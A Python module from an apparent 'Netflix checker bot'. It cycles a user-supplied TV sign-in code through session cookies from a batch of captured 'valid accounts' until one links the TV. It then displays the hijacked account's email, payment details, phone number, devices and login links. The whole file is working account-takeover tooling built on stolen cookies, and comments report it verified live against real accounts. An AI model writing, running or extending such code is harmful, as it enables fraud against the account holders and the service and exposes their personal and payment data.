"""TV login for the Netflix checker bot (requests-only, no browser).

The user sends the 8-digit code from their TV; the bot tries the
loaded VALID accounts one by one until one links the TV.

The Netflix work is REUSED, not re-implemented: every attempt goes
through ``NetflixClient`` from ``~/workspace/netflix-activate/
netflix.py`` — ``check_session`` (skip dead accounts),
``load_tv2_entrypoint`` (SSR /tv2 page, CLCSHookV2 fallback) and
``submit_tv2_code`` (CLCSScreenUpdate GraphQL mutation). This module
only adds the multi-account loop and the success classification.

Verified live 2026-12-07: a fresh code returns the next screen
``loginLinkFromTvApproved`` — the TV signed in (owner confirmed on
the TV). A dummy/wrong code returns ``invalid_code`` ("That code was
incorrect"). netflix.py's own classifier does not (yet) know the
``loginLinkFromTvApproved`` screen, so the verdict here is:
  - next screen == "loginLinkFromTvApproved" -> success
  - netflix.py classification == "success"   -> success
  - classification == "invalid_code"         -> invalid_code
  - anything else                             -> failed
The devices list is NOT used as the proof: it lags behind the TV
sign-in (verified live), and polling it would cost 30s per account.
"""

from __future__ import annotations

import re
import sys

import uiformat

sys.path.insert(0, "/home/hatch/workspace/netflix-activate")
import netflix as nfx  # noqa: E402  (reused, not re-implemented)

TV_TIMEOUT = 30
# A TV code lives ~15 min; at ~5-10s per attempt the first accounts
# are the ones that matter. Trying hundreds would only burn time on
# an already-expired code.
MAX_ACCOUNTS_PER_CODE = 30

_CODE_RE = re.compile(r"(?<!\d)(\d{8})(?!\d)")
SUCCESS_SCREEN = "loginLinkFromTvApproved"


def extract_tv_code(text):
    """The 8-digit TV code in a message, or None.

    Accepts "63654231", "6365-4231", "6365 4231" and a code embedded
    in other text. A longer digit run (9+ digits) is not a code.
    """
    if not text:
        return None
    digits = re.sub(r"\D", "", text)
    if len(digits) == 8:
        return digits
    match = _CODE_RE.search(text)
    return match.group(1) if match else None


def classify_tv_submit(cls, detail, result):
    """Verdict for one submit_tv2_code() result.

    Returns (verdict, detail) with verdict in
    {"success", "invalid_code", "failed"}.
    """
    screen = (result or {}).get("screen") or {}
    view = (screen.get("loggingViewName") or "").strip()
    if view == SUCCESS_SCREEN:
        return "success", "TV signed in (%s)" % view
    if cls == "success":
        return "success", detail or "TV signed in"
    if cls == "invalid_code":
        return "invalid_code", detail or "code was incorrect or expired"
    if cls == "unavailable":
        return "failed", "Netflix unreachable (%s)" % (detail or "?")
    return "failed", detail or ("unexpected result: %s"
                                % (view or cls or "?"))


def try_one_account(cookies, code, client_factory=None):
    """Try the TV code on ONE account.

    Returns {"ok", "verdict", "detail", "account"} where account is
    {email, country, plan, name} (from the session check) and
    verdict is "success" | "invalid_code" | "failed" | "dead".
    ``client_factory`` is injectable for tests (default:
    nfx.NetflixClient).
    """
    factory = client_factory or nfx.NetflixClient
    try:
        client = factory(cookies, timeout=TV_TIMEOUT)
    except Exception as exc:  # noqa: BLE001 - never crash the loop
        return {"ok": False, "verdict": "failed",
                "detail": "client error: %s" % type(exc).__name__,
                "account": None}
    try:
        session = client.check_session()
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "verdict": "failed",
                "detail": "session check failed: %s"
                          % type(exc).__name__,
                "account": None}
    account = {k: session.get(k) for k in
               ("email", "country", "plan", "name")}
    if not session.get("alive"):
        # A network failure (browse page unreachable) is NOT a dead
        # account — the session was never proven dead. Report it as
        # a transient failure so the loop does not count the account
        # as dead and the user is not told the accounts are dead
        # when the network is down.
        if session.get("network_error"):
            return {"ok": False, "verdict": "failed",
                    "detail": session.get("detail")
                              or "session check failed (network error)",
                    "account": account}
        return {"ok": False, "verdict": "dead",
                "detail": session.get("detail") or "session dead",
                "account": account}
    try:
        entry = client.load_tv2_entrypoint()
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "verdict": "failed",
                "detail": "entrypoint failed: %s" % type(exc).__name__,
                "account": account}
    if not entry:
        return {"ok": False, "verdict": "failed",
                "detail": "no usable TV code-entry screen",
                "account": account}
    try:
        cls, detail, result, _status = client.submit_tv2_code(code, entry)
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "verdict": "failed",
                "detail": "submit failed: %s" % type(exc).__name__,
                "account": account}
    verdict, vdetail = classify_tv_submit(cls, detail, result)
    return {"ok": verdict == "success", "verdict": verdict,
            "detail": vdetail, "account": account}


def try_tv_login(code, accounts, progress_cb=None, attempt_fn=None,
                 max_accounts=MAX_ACCOUNTS_PER_CODE):
    """Try the TV code on the loaded accounts, one by one, in order.

    ``accounts`` is a list of {"cookies": {...}, "capture": {...}}
    (the hits from a batch check). Stops at the first success — the
    code is consumed by it. ``progress_cb`` is called as
    ``progress_cb(tried, total, account_label)`` before each attempt.
    ``attempt_fn`` is the per-account try (default: try_one_account);
    it is injectable so tests can use a fake.

    Returns {"ok", "verdict", "account", "tried", "total",
    "last_detail"} where verdict is "success" | "invalid_code" |
    "failed" | "no_accounts". "invalid_code" only when every tried
    account said the code was wrong — the code is code-global, so
    one invalid_code does not stop the loop (a stale entrypoint can
    misfire), but all-invalid means the code is dead.
    """
    accounts = list(accounts or [])[:max_accounts]
    total = len(accounts)
    if total == 0:
        return {"ok": False, "verdict": "no_accounts", "account": None,
                "tried": 0, "total": 0,
                "last_detail": "no valid accounts loaded"}
    attempt = attempt_fn or try_one_account
    tried = 0
    last_detail = ""
    saw_invalid = 0
    for acc in accounts:
        tried += 1
        capture = acc.get("capture") or {}
        label = (capture.get("email") or "account %d" % tried)
        if progress_cb is not None:
            try:
                progress_cb(tried, total, label)
            except Exception:
                pass
        res = attempt(acc.get("cookies") or {}, code)
        last_detail = res.get("detail") or ""
        if res.get("ok"):
            # The loaded capture is the RICH one (price, payment,
            # phone, profiles, devices, links from the batch check);
            # the per-attempt account is thin (email/country/plan/
            # name from check_session) but fresher. Merge: capture
            # first, fresh fields overlay — so the success message
            # shows the full capture, not just 4 lines.
            merged = dict(capture or {})
            merged.update(res.get("account") or {})
            return {"ok": True, "verdict": "success",
                    "account": merged,
                    "tried": tried, "total": total,
                    "last_detail": last_detail}
        if res.get("verdict") == "invalid_code":
            saw_invalid += 1
    verdict = "invalid_code" if saw_invalid == tried else "failed"
    return {"ok": False, "verdict": verdict, "account": None,
            "tried": tried, "total": total,
            "last_detail": last_detail}


def format_tv_progress(tried, total, label):
    """Progress text for the TV login (edited in place, HTML).

    Animated bar + percentage, a spinner frame that changes with
    ``tried``, and the account being tried.
    """
    return ("<b>%s TV Login</b>\n"
            "%s\n"
            "%s Trying account %d/%d\n"
            "👤 %s"
            % (uiformat.pe("bolt", "📺"),
               uiformat.progress_bar(tried, total),
               uiformat.spinner(tried), tried, total,
               uiformat.safe(label)))


def _fmt(value, default="—"):
    if value is None or value == "":
        return default
    # Page text can carry lone surrogates that crash UTF-8 encoding
    # — drop them here so every rendered value is safe.
    return str(value).encode("utf-8", errors="replace").decode("utf-8")


def format_tv_success(account, tried):
    """Success reply: which account linked the TV, full capture (HTML).

    Same fields as a checker HIT block (price, payment, phone,
    profiles, devices, status flags, login links) — the account
    that just worked deserves the whole capture, not 4 lines.
    The raw cookie is NEVER printed here.
    """
    account = account or {}
    pay = account.get("payment") or {}
    devices = account.get("devices") or []
    profiles = account.get("profiles") or []
    links = account.get("links") or {}
    rows = [
        ("Email", _fmt(account.get("email"))),
        ("Country", _fmt(account.get("country"))),
        ("Plan", _fmt(account.get("plan"))),
        ("Price", _fmt(account.get("plan_price"))),
        ("Quality", _fmt(account.get("quality")
                          or account.get("video_quality"))),
        ("Streams", _fmt(account.get("max_streams"))),
        ("Member Since", _fmt(account.get("member_since"))),
        ("Next Billing", _fmt(account.get("next_billing"))),
        ("Payment", "%s %s •••• %s" % (
            _fmt(pay.get("type")), _fmt(pay.get("method"), ""),
            _fmt(pay.get("last4")))),
        ("Phone", _fmt(account.get("phone"))),
        ("Extra Member", _fmt(account.get("extra_members"))),
        ("Profiles", ", ".join(profiles) if profiles
                     else _fmt(account.get("num_profiles"))),
    ]
    if account.get("email_verified") is not None:
        rows.append(("Email Verified", str(account["email_verified"])))
    if account.get("membership_status"):
        rows.append(("Membership", account["membership_status"]))
    if account.get("free_trial") is not None:
        rows.append(("Free Trial", str(account["free_trial"])))
    if account.get("hold_status"):
        rows.append(("On Hold", account["hold_status"]))
    if account.get("is_test_account") is not None:
        rows.append(("Test Account", str(account["is_test_account"])))
    if account.get("is_kids") is not None:
        rows.append(("Kids Account", str(account["is_kids"])))
    if account.get("is_dvd") is not None:
        rows.append(("DVD", str(account["is_dvd"])))
    name = account.get("name")
    if name and name not in profiles:
        rows.append(("Profile", name))
    sections = [{"header": "Account", "rows": rows,
                 "slot": "user", "fallback": "👤"}]
    if devices:
        sections.append({
            "header": "Devices",
            "bullets": ["%s (last: %s)" % (
                _fmt(dev.get("name")),
                _fmt(dev.get("most_recent_download")))
                for dev in devices],
            "slot": "bolt", "fallback": "📺"})
    else:
        sections[-1]["rows"].append(("Devices", "—"))
    if links:
        link_bullets = []
        if links.get("login"):
            link_bullets.append("Login Link: %s" % links["login"])
        if links.get("desktop"):
            link_bullets.append("PC Login: %s" % links["desktop"])
        if links.get("phone"):
            link_bullets.append("Phone Login: %s" % links["phone"])
        if links.get("tv"):
            link_bullets.append("TV Login: %s" % links["tv"])
        sections.append({
            "header": "Login Links (token expires %s)"
                      % _fmt(account.get("token_expires"), "today"),
            "bullets": link_bullets,
            "slot": "key", "fallback": "🔑"})
    return uiformat.capture_card(
        "TV logged in!", sections,
        footer="Your TV should now be signed in.\n"
               "Tried %d account(s) — this one worked." % tried,
        title_slot="netflix", title_fallback="▶")


def format_tv_failure(verdict, tried, total, detail):
    """Failure reply: what went wrong and what to do next (HTML)."""
    if verdict == "invalid_code":
        return (
            "<b>%s TV login failed — code invalid or expired.</b>\n\n"
            "Netflix rejected the code on all %d account(s) tried.\n"
            "Get a fresh code from the TV (it changes every few\n"
            "minutes) and send it here."
            % (uiformat.pe("error", "❌"), tried))
    if verdict == "no_accounts":
        return (
            "<b>%s No valid accounts loaded.</b>\n\n"
            "Send a cookie file first (Check mode) so I have live\n"
            "accounts to try, then send the 8-digit code from the TV."
            % uiformat.pe("error", "❌"))
    return (
        "<b>%s TV login failed.</b>\n\n"
        "Tried %d/%d account(s): %s\n\n"
        "Try again with a fresh code from the TV."
        % (uiformat.pe("error", "❌"), tried, total,
           detail or "no success signal"))
